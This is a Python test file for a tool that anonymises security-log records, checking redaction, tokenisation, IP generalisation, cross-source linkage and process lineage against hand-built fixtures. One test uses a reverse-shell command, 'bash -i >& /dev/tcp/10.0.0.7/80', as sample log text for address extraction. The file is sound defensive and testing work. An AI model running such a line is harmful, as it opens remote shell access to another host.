"""Synthetic checks: every rule is exercised on records whose answer is known by hand."""
import exposure
import linkage
from lineage import lineage
from premises import premises
from replay import AMBIGUOUS, CONTRADICTED, UNIQUE, Challenge, score
from telemetry import addresses_in, all_identities
from treatments import REDACTED, TREATMENTS, apply

TREATMENT = {t.name: t for t in TREATMENTS}
CORPUS = {
    "a": [{"Source IP": "10.0.0.1", "Command": "ping 10.0.0.9", "Start Time": "100"},
          {"Source IP": "10.0.0.1", "Command": "ls", "Start Time": "200"},
          {"Source IP": "10.0.0.2", "Command": "ls", "Start Time": "300"}],
    "b": [{"Source IP": "10.0.0.1", "Command": "id", "Start Time": "172800"}],
}


def challenge(**changes):
    base = dict(id="c", family="a", kind="identity", select="Source IP", pick="top",
                answer="10.0.0.1")
    return Challenge(**{**base, **changes})


def verdict(treatment, **changes):
    return score(apply(TREATMENT[treatment], CORPUS), challenge(**changes)).verdict


def test_untreated_verdicts():
    assert verdict("candidate") == UNIQUE
    assert verdict("candidate", pick="distinct") == AMBIGUOUS
    assert verdict("candidate", answer="10.0.0.2") == CONTRADICTED


def test_consistent_tokens_keep_the_answer_and_removal_loses_it():
    assert verdict("token_family") == verdict("token_global") == UNIQUE
    assert verdict("all_removed") == CONTRADICTED


def test_record_tokens_break_counting_but_not_a_single_event():
    assert verdict("token_record") != UNIQUE
    assert verdict("token_record", pick="last", answer="10.0.0.2") == UNIQUE


def test_generalization_merges_entities_of_one_network():
    assert verdict("ip_24") == CONTRADICTED


def test_core_removal_leaves_embedded_address_and_full_removal_does_not():
    core = apply(TREATMENT["core_removed"], CORPUS).corpus["a"][0]
    full = apply(TREATMENT["all_removed"], CORPUS).corpus["a"][0]
    assert core["Source IP"] == REDACTED and "10.0.0.9" in core["Command"]
    assert not any(value.startswith("10.") for value in all_identities(full))


def test_token_scope_controls_links_between_sources():
    shared = {name: linkage.pair_matrix(apply(TREATMENT[name], CORPUS).corpus)[0]["shared"]
              for name in ("token_global", "token_family")}
    assert shared == {"token_global": 1, "token_family": 0}


def test_gap_is_zero_for_overlap_and_none_without_time():
    assert linkage.gap_days((0, 10), (5, 20)) == 0
    assert linkage.gap_days((0, 0), (86400, 90000)) == 1
    assert linkage.gap_days(None, (0, 1)) is None


def test_placeholder_is_not_lineage():
    record = {"File Name (custom)": "x.exe", "Process ID (custom)": 4,
              "Parent Image File Name (custom)": "N/A", "Parent Command Line (custom)": "N/A"}
    assert lineage([record]) == {"process": 1, "parent": 0, "grandparent": 0}


def test_generalization_never_adds_links():
    originals = exposure.entity_links(apply(TREATMENT["candidate"], CORPUS))
    merged = exposure.entity_links(apply(TREATMENT["ip_24"], CORPUS))
    assert originals == {"recurring_within": 1, "recurring_across": 1}
    assert merged["recurring_across"] <= originals["recurring_across"]


def test_software_version_is_not_an_address():
    assert addresses_in("Chrome/109.0.0.0; rv:11.0.0.1) V1.2.3.4 bash -i >& /dev/tcp/10.0.0.7/80") == ["10.0.0.7"]


def test_relaxed_match_joins_short_and_qualified_names():
    corpus = {"a": [{"Username": "CORP\\\\Maria", "Source IP": "10.1.2.3"}],
              "b": [{"Username": "maria", "Source IP": "10.1.2.9"}]}
    assert linkage.pair_matrix(corpus)[0]["shared"] == 0
    assert linkage.relaxed_pairs(corpus) == [{"a": "a", "b": "b", "networks": 1, "names": 1}]


def test_removal_mark_is_no_answer_even_when_it_hides_one_value():
    corpus = {"a": [{"Source IP": "10.0.0.1"}, {"Source IP": "10.0.0.1"}]}
    assert score(apply(TREATMENT["core_removed"], corpus), challenge()).verdict == CONTRADICTED


def test_premises_tell_injective_from_merging_treatments():
    found = {name: premises(CORPUS, apply(TREATMENT[name], CORPUS), [challenge()])
             for name in ("token_family", "token_global", "ip_24")}
    assert found["token_family"] == {"merged": 0, "common": 0, "same_selection": 1}
    assert found["token_global"]["common"] == 1 and found["ip_24"]["merged"] == 1


def test_address_that_opens_a_longer_one_is_replaced_whole():
    corpus = {"a": [{"Command": "ping 10.0.0.1 10.0.0.10"}]}
    treated = apply(TREATMENT["token_family"], corpus)
    left, right = treated.corpus["a"][0]["Command"].split()[1:]
    assert treated.origins["a"] == {left: {"10.0.0.1"}, right: {"10.0.0.10"}}


def test_the_removal_mark_links_nobody():
    corpus = {name: [{"Username": "alice"}] * 2 for name in "ab"}
    links = exposure.entity_links(apply(TREATMENT["all_removed"], corpus))
    assert links == {"recurring_within": 0, "recurring_across": 0}


def test_windows_are_published_without_dates():
    corpus = {"a": [{"Start Time": "2024-01-01 00:00:00"}], "b": [{"Start Time": "2024-01-03 12:00:00"}],
              "c": [{"Username": "ana"}]}
    assert linkage.relative_windows(corpus) == {"a": [0.0, 0.0], "b": [2.5, 2.5], "c": None}
